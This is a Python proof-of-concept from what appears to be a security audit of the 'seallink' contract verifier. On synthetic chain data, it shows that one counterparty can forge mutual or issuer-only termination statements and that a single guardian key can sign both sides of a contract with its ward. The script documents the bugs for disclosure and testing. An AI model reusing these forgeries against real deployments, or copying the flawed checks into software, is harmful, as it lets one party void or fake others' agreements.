#!/usr/bin/env python3
"""PoC for H-S4-14 (Class I — MEDIUM): Single-Party Detached `both_together`/`issuer_only`
Termination Forgery & Guardian-Ward 1-Key Self-Contract Loophole.

Normative Citations & Code Locations:
  - spec/SPEC-05-contracts-and-credentials.md §2.1 item 1 (L28), §2.3 item 3 (L72)
  - tools/seallink_verifier.py:
      - verify_termination (L15648-15909): detached (`spend_txid=None`) verification checks ONLY that
        the single SignatureSet matches *some* party in `contract.parties[]` — permitting counterparty `P_2`
        to unilaterally forge and ADMIT `"both_together"` (on `both_of_2` / `arbiter_or_both`) AND
        `"issuer_only"` (on `key` / `multisig`) termination statements!
      - verify_contract_assents (L9709-9719): enforces pairwise pubkey disjointness ONLY across
        parties carrying static `signing_policy`, omitting ward guardian assent keys — permitting sole
        guardian `G_1` to sign BOTH autonomous `parties[0]` and ward `parties[1]` assents with the
        exact same single key `K_g1`!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT A (Single-Party Detached `"both_together"` & `"issuer_only"` Forgery):
     - Counterparty `P_2` (client, NOT issuer and WITHOUT Party 1's signature!) signs detached
       `seallink-termination/1(termination_branch="both_together")` on a `both_of_2` contract -> **ADMIT**!
     - Same `P_2` signs detached `seallink-termination/1(termination_branch="issuer_only")` on a
       `key` (`issuer_only`) contract -> **ADMIT**!
  2. POSITIVE EXPLOIT B (Guardian-Ward 1-Key Self-Contract):
     - Sole 1-of-1 guardian `G_1` (key `K_g1`) constructs a 2-party contract between `parties[0]`
       (`signing_policy = [K_g1]`) and `parties[1]` (`ward_origin_id = O_ward`) and signs BOTH assents
       using the exact same single key `K_g1` -> `verify_contract_assents` returns **ADMIT**!
  3. NEGATIVE CONTROL:
     - Autonomous + autonomous 2-party contract reusing `K_g1` in both `parties[].signing_policy`
       cleanly refuses `CONTRACT_TERMS_MISMATCH`!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-14:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-14-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    o = copy.deepcopy(outs)
    if opreturn_hex is not None and "0" not in o:
        o["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": o,
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], first_h: int = 748000, upd_h: int = 748100) -> None:
    rec = make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ch = _make_chain()

    kp1, kp2 = _kp("p1-iss"), _kp("p2-client")
    ks1, ks2 = _kp("seal1"), _kp("seal2")

    # === EXPLOIT A: Single-Party Detached both_together & issuer_only Termination Forgery ===
    c_both = {
        "clause_commitments": [_h32("cl")], "contract_salt": _h32("cs1"), "genesis": GENESIS, "network": "main",
        "parties": [
            {"party_id": "issuer", "role": "service", "signing_policy": {"m": 1, "pks": [kp1["xonly"]]}},
            {"party_id": "client", "role": "client", "signing_policy": {"m": 1, "pks": [kp2["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(ks1["pk33"], ks2["pk33"])}, "txid": _h32("s-both"), "vout": 0},
        "type": "seallink-contract/1", "window": {"not_before_height": 749000},
    }
    c_iss_only = {
        **c_both,
        "contract_salt": _h32("cs2"),
        "seal": {"script_policy": {"kind": "key", "pk": ks1["pk33"]}, "txid": _h32("s-iss"), "vout": 0},
    }
    assert validate_against_schema("schemas/contract.schema.json#/$defs/Contract", c_both) is None
    assert validate_against_schema("schemas/contract.schema.json#/$defs/Contract", c_iss_only) is None

    v0 = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    # Counterparty P_2 (client) unilaterally signs BOTH "both_together" AND "issuer_only"!
    t_both_forged = sl.sign_envelope({
        "contract_id": sl.object_id(c_both), "genesis": GENESIS, "issued_at": ch["now"] - 10, "network": "main",
        "reason": "Forged mutual waiver by P2 alone", "termination_branch": "both_together", "type": "seallink-termination/1",
    }, [kp2["sk"]])
    t_iss_forged = sl.sign_envelope({
        "contract_id": sl.object_id(c_iss_only), "genesis": GENESIS, "issued_at": ch["now"] - 10, "network": "main",
        "reason": "Forged issuer_only termination by non-issuer P2", "termination_branch": "issuer_only", "type": "seallink-termination/1",
    }, [kp2["sk"]])
    assert v0.verify_termination(t_both_forged, c_both, _clean_ch(ch)).verdict == "ADMIT"
    assert v0.verify_termination(t_iss_forged, c_iss_only, _clean_ch(ch)).verdict == "ADMIT"

    # === EXPLOIT B: Guardian-Ward 1-Key Self-Contract Loophole ===
    ki_o, ki_cred = _kp("reg-o"), _kp("reg-cred")
    kd, ka, kc, k_bs, k_ss = _kp("disp"), _kp("arb"), _kp("chal"), _kp("bs"), _kp("ss")
    kg1_o, k_g1, kg1_s, kw_o = _kp("g1-o"), _kp("g1-sole-key"), _kp("g1-s"), _kp("ward-o")

    iss_reg = {"txid": _h32("reg-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg}
    iss_rpin = {**iss_pin, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    _add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}})

    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    _add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": k_g1["xonly"]}})

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk = sl.compile_script_policy(vac_pol)[0].hex()
    bs_tx, ss_tx, ros_tx, vac_tx, rs_tx = _h32("bs"), _h32("ss"), _h32("ros"), _h32("vac"), _h32("rs")
    _add_tx(ch, bs_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch, ss_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    _add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    _add_tx(ch, rs_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    dsalt = _h32("dsalt")
    q1 = {"den": 1, "min": 1, "num": 1}
    w_orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q1, "custody_change": q1, "effect_grant": q1, "routine_read": q1},
            "revision": 1, "revision_size": 1, "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(dsalt, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_rpin,
        "name_recovery": {"arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"], "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rs_tx, "vout": 0}},
        "network": "main", "origin_class": "agent", "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"], "type": "seallink-origin/1",
    }
    w_orig = sl.sign_envelope(w_orig_p, [ki_cred["sk"]])
    w_oid = sl.object_id(w_orig_p)
    w_atx = _h32("w-atx")
    _add_tx(ch, w_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(w_orig)).hex())
    w_reg = {"txid": _h32("w-fu"), "vout": 0}
    w_bnd = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main", "origin_id": w_oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1, "type": "seallink-name-binding/1"}
    w_btx = _h32("w-btx")
    ch["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = w_btx
    _add_tx(ch, w_btx, 748500, {}, inputs=[_w_in(ch, bs_tx, 0, k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    _add_name(ch, "id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": w_oid}}, first_h=748400, upd_h=748600)

    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"])}
    act_spk = sl.compile_script_policy(act_pol)[0].hex()
    g1_rec_p = {
        "activation_mode": "initial", "active_policy": act_pol, "active_vout": 1, "genesis": GENESIS,
        "guardian": g1_pin, "issuer": iss_rpin, "network": "main", "origin_id": w_oid,
        "prev_outpoint": {"txid": vac_tx, "vout": 0}, "revision": 1, "slot": 1,
        "term": {"mode": "indefinite"}, "type": "seallink-guardian/1",
    }
    g1_rec = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
    g1_as = sl.sign_envelope({
        "expires_at": ch["block_times"]["748700"] + 3600, "genesis": GENESIS,
        "issued_at": ch["block_times"]["748700"] - 60, "network": "main", "nonce": _h32("g1-an"),
        "party_id": "g1", "party_name": "id/g1", "party_role": "guardian",
        "target_id": sl.object_id(g1_rec_p), "target_type": "seallink-guardian/1", "type": "seallink-assent/1",
    }, [k_g1["sk"]])
    act_tx = _h32("act-tx")
    ch["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = act_tx
    vac_ws = sl.compile_script_policy(vac_pol)[1]
    assert vac_ws is not None
    _add_tx(ch, act_tx, 748700, {"1": {"script_pubkey_hex": act_spk, "value_sat": 1000}}, inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_rec)).hex())

    ob_w = {
        "guardian_assents": [g1_as], "guardian_records": [g1_rec],
        "initial_guardian_disclosures": {"1": {"salt_hex": dsalt}},
        "name_binding": w_bnd, "name_binding_txid": w_btx, "origin": w_orig, "origin_anchor_txid": w_atx,
    }
    iss_trust_pin = {"name": iss_pin["name"], "registration": iss_pin["registration"]}
    v_w = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, trusted_origin_issuer_pins=[iss_trust_pin], enabled_modules=ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)

    c_self_ward = {
        "clause_commitments": [_h32("cl")], "contract_salt": _h32("cs-self-ward"), "genesis": GENESIS, "network": "main",
        "parties": [
            {"name_pin": g1_pin, "party_id": "self", "role": "service", "signing_policy": {"m": 1, "pks": [k_g1["xonly"]]}},
            {"name_pin": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg}, "party_id": "ward", "role": "client", "ward_origin_id": w_oid},
        ],
        "profile": "seallink/service-v1", "type": "seallink-contract/1", "window": {"not_before_height": 749000},
    }
    cid_sw = sl.object_id(c_self_ward)
    # G1 signs BOTH autonomous party AND ward party assents using the EXACT SAME SINGLE KEY k_g1!
    as_self = sl.sign_envelope({
        "expires_at": ch["now"] + 3600, "genesis": GENESIS, "issued_at": ch["now"] - 10, "network": "main",
        "nonce": _h32("n-self"), "party_id": "self", "party_name": "id/g1", "party_role": "service",
        "target_id": cid_sw, "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }, [k_g1["sk"]])
    as_ward = sl.sign_guardian_envelope({
        "expires_at": ch["now"] + 3600, "genesis": GENESIS,
        "guardian_context": {"event_class": "contract_assent", "origin_id": w_oid, "revision": 1, "ward_name": "id/ward1"},
        "issued_at": ch["now"] - 10, "network": "main", "nonce": _h32("n-ward"),
        "party_id": "ward", "party_name": "id/ward1", "party_role": "client",
        "target_id": cid_sw, "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }, [{"guardian_name": "id/g1", "revision": 1, "signers": [k_g1["sk"]], "slot": 1}])

    res_sw = v_w.verify_contract_assents(c_self_ward, [as_self, as_ward], ob_w, _clean_ch(ch))
    assert res_sw.verdict == "ADMIT", f"Expected 1-key guardian-ward self-contract ADMIT, got {res_sw}"

    # NEGATIVE CONTROL: Autonomous + autonomous 1-key self-contract refuses CONTRACT_TERMS_MISMATCH!
    c_auto_self = {
        **c_self_ward,
        "parties": [
            {"name_pin": g1_pin, "party_id": "p1", "role": "service", "signing_policy": {"m": 1, "pks": [k_g1["xonly"]]}},
            {"party_id": "p2", "role": "client", "signing_policy": {"m": 1, "pks": [k_g1["xonly"]]}},
        ],
    }
    res_neg = v_w.verify_contract_assents(c_auto_self, [], None, _clean_ch(ch))
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "CONTRACT_TERMS_MISMATCH", res_neg

    print("PASS H-S4-14 (Class I MEDIUM): Single party P2 unilaterally forged detached both_together & issuer_only "
          "terminations (ADMIT); sole guardian G1 signed BOTH autonomous & ward contract assents with 1 single key "
          "K_g1 (ADMIT), while autonomous+autonomous control refused CONTRACT_TERMS_MISMATCH.")


if __name__ == "__main__":
    main()
